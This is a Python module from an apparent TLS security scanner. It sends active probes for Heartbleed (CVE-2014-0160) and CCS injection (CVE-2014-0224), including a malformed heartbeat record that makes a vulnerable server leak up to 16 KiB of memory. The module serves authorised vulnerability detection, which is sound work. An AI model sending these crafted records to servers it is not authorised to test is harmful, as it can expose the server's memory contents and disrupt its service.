"""Active probes: checks that send crafted, potentially disruptive traffic.

These are not passive observation -- they poke the server with malformed input to
see how it reacts, so they run only behind ``--active`` and against a server you
are authorised to test. For now: Heartbleed (CVE-2014-0160), which needs no
completed handshake -- the malformed heartbeat is sent in the clear, right after
the server's opening record, and a vulnerable server answers with a chunk of its
own memory.
"""

from __future__ import annotations

import socket
from dataclasses import dataclass
from typing import List, Optional

from .. import netio
from .constants import (
    CONTENT_TYPE_ALERT,
    CONTENT_TYPE_CHANGE_CIPHER_SPEC,
    CONTENT_TYPE_HANDSHAKE,
    CONTENT_TYPE_HEARTBEAT,
    PROTOCOL_VERSIONS,
    SIGNATURE_SCHEMES,
    offered_groups,
)
from .messages import build_client_hello
from .probe import DEFAULT_TIMEOUT, _recv_exact
from .tls12 import _read_flight

_TLS12 = PROTOCOL_VERSIONS[1]
_BY_CODE = {version.code: version for version in PROTOCOL_VERSIONS}
#: What the probes offer when the caller has no enumeration to hand: a spread of common
#: suites, the static-RSA and CBC ones the vulnerable OpenSSL releases were deployed with
#: included, so a server has something to pick.
DEFAULT_CIPHERS = [
    0xC02F, 0xC02B, 0xC030, 0xC02C, 0xC027, 0xC023, 0xC013, 0xC009, 0xC014, 0xC00A,
    0x009E, 0x0067, 0x0033, 0x0039, 0x009C, 0x009D, 0x003C, 0x003D, 0x002F, 0x0035,
    0x000A,
]
#: Every group a server may take (X448, ffdhe, Brainpool too): the probes read the answer
#: to the hello, never compute a key, and a refused hello measures nothing (R6-BC-01).
_GROUPS = offered_groups([0x001D, 0x0017, 0x0018, 0x0019, 0x0015, 0x0013])
_SIGNATURE_SCHEMES = list(SIGNATURE_SCHEMES)


def _version_bytes(version: int) -> bytes:
    return version.to_bytes(2, "big")


def _malformed_heartbeat(version: int) -> bytes:
    """heartbeat_request(1), payload_length 0x4000, and no actual payload, in a record of
    the negotiated version: a server that honours the length leaks up to 16 KiB of its
    memory."""
    return bytes([CONTENT_TYPE_HEARTBEAT]) + _version_bytes(version) + b"\x00\x03\x01\x40\x00"


def _early_change_cipher_spec(version: int) -> bytes:
    """A ChangeCipherSpec sent too early -- before the ClientKeyExchange."""
    return bytes([CONTENT_TYPE_CHANGE_CIPHER_SPEC]) + _version_bytes(version) + b"\x00\x01\x01"


def _hello(version: int, ciphers: Optional[List[int]], sni: str, heartbeat: bool = False) -> bytes:
    return build_client_hello(
        _BY_CODE.get(version, _TLS12),
        list(ciphers) if ciphers else list(DEFAULT_CIPHERS),
        server_name=sni,
        groups=_GROUPS,
        signature_schemes=_SIGNATURE_SCHEMES,
        heartbeat=heartbeat,
        offer_extended_master_secret=True,  # as the enumeration's accepted hello (R7-W-01)
    )


@dataclass
class HeartbleedResult:
    """The outcome of the Heartbleed probe."""

    vulnerable: bool = False
    detail: str = ""
    tested: bool = False
    """Whether the server took the hello and the heartbeat was put to it: a hello it
    refused (an alert, a close) asked nothing, and "not vulnerable" would be a guess."""


#: What a probe says when the server refused its hello: nothing was asked.
HELLO_REFUSED = "the server refused the probe's hello"

#: The CCS probe's answer when the scanner itself stopped waiting for the reply.
_CUT_SHORT = "not measured: the wait for the reply was cut short"


@dataclass
class CcsInjectionResult:
    """The outcome of the CCS-injection probe."""

    vulnerable: bool = False
    detail: str = ""
    tested: bool = False
    """Whether the server sent its flight and the early ChangeCipherSpec was put to it."""


def _read_record(sock: socket.socket) -> Optional[bytes]:
    header = _recv_exact(sock, 5)
    if header is None:
        return None
    length = int.from_bytes(header[3:5], "big")
    fragment = _recv_exact(sock, length)  # returns b"" for a zero-length record
    if fragment is None:
        return None
    return header + fragment


def check_heartbleed(
    host: str,
    port: int,
    sni: str = "",
    timeout: float = DEFAULT_TIMEOUT,
    version: int = 0x0303,
    ciphers: Optional[List[int]] = None,
) -> HeartbleedResult:
    """Probe for Heartbleed (CVE-2014-0160). Sends one malformed heartbeat.

    ``version`` and ``ciphers`` are what the server was seen to accept: the vulnerable
    OpenSSL 1.0.1 releases sit in front of TLS 1.0-only and CBC-only servers as often
    as anything, and a hello offering what they refuse proves nothing."""
    hello = _hello(version, ciphers, sni, heartbeat=True)
    try:
        sock = netio.connect((host, port), timeout)
    except OSError:
        return HeartbleedResult(detail="connection failed")
    try:
        sock.settimeout(timeout)
        sock.sendall(hello)
        first = _read_record(sock)
        if first is None:
            return HeartbleedResult(detail="no response from the server")
        if first[0] != CONTENT_TYPE_HANDSHAKE:
            # The hello was refused (an alert): nothing was asked about the heartbeat.
            return HeartbleedResult(detail=HELLO_REFUSED)
        sock.sendall(_malformed_heartbeat(version))
        # Read on past the rest of the flight; a heartbeat record is the tell.
        for _ in range(16):
            record = _read_record(sock)
            if record is None:
                break
            if record[0] == CONTENT_TYPE_HEARTBEAT:
                leaked = int.from_bytes(record[3:5], "big")
                if leaked > 3:  # more than the 3-byte request: memory came back
                    return HeartbleedResult(
                        vulnerable=True, tested=True, detail=f"the server leaked {leaked} bytes"
                    )
                return HeartbleedResult(
                    tested=True, detail="the heartbeat was answered without a leak")
            if record[0] == CONTENT_TYPE_ALERT:
                return HeartbleedResult(tested=True, detail="the server refused the heartbeat")
    except OSError:
        return HeartbleedResult(detail="network error during the probe")
    finally:
        sock.close()
    return HeartbleedResult(tested=True, detail="no heartbeat response")


def check_ccs_injection(
    host: str,
    port: int,
    sni: str = "",
    timeout: float = DEFAULT_TIMEOUT,
    version: int = 0x0303,
    ciphers: Optional[List[int]] = None,
) -> CcsInjectionResult:
    """Probe for CCS injection (CVE-2014-0224). Sends a ChangeCipherSpec too early.

    A patched server rejects it with an alert; a vulnerable one accepts it -- and
    then waits, silently, for the rest of a handshake keyed from an empty secret.
    """
    hello = _hello(version, ciphers, sni)
    try:
        sock = netio.connect((host, port), timeout)
    except OSError:
        return CcsInjectionResult(detail="connection failed")
    try:
        sock.settimeout(timeout)
        sock.sendall(hello)
        _flight, error = _read_flight(sock)
        if error is not None:
            # The hello was refused or the flight never came: the early ChangeCipherSpec
            # was never put to the server.
            return CcsInjectionResult(detail=f"{HELLO_REFUSED}: {error}")
        sock.sendall(_early_change_cipher_spec(version))
        try:
            reply = sock.recv(5)
        except (TimeoutError, socket.timeout) as exc:
            # Neither an alert nor a close: the server accepted the early CCS -- unless it
            # was this client that stopped listening (the address's or the connection's
            # time ran out, or the scan was cancelled: netio.DeadlineError): a silence the
            # scanner cut short is not one it observed (R3-B-02). That failure is already
            # noted, so the measurement is retried or recorded as lost.
            # socket.timeout only became an alias of TimeoutError in 3.10; on the
            # 3.9 the tool still supports it is a distinct OSError subclass, so it
            # must be named explicitly or this "held open" verdict is missed.
            cut = isinstance(exc, netio.DeadlineError)
            return CcsInjectionResult(
                vulnerable=not cut, tested=not cut,
                detail=_CUT_SHORT if cut else "an early ChangeCipherSpec held open",
            )
        if not reply:
            return CcsInjectionResult(
                tested=True, detail="the server closed on the early ChangeCipherSpec")
        if reply[0] == CONTENT_TYPE_ALERT:
            return CcsInjectionResult(
                tested=True, detail="the server rejected the early ChangeCipherSpec")
        return CcsInjectionResult(
            vulnerable=True, tested=True, detail="the server tolerated an early ChangeCipherSpec"
        )
    except OSError:
        return CcsInjectionResult(detail="network error during the probe")
    finally:
        sock.close()
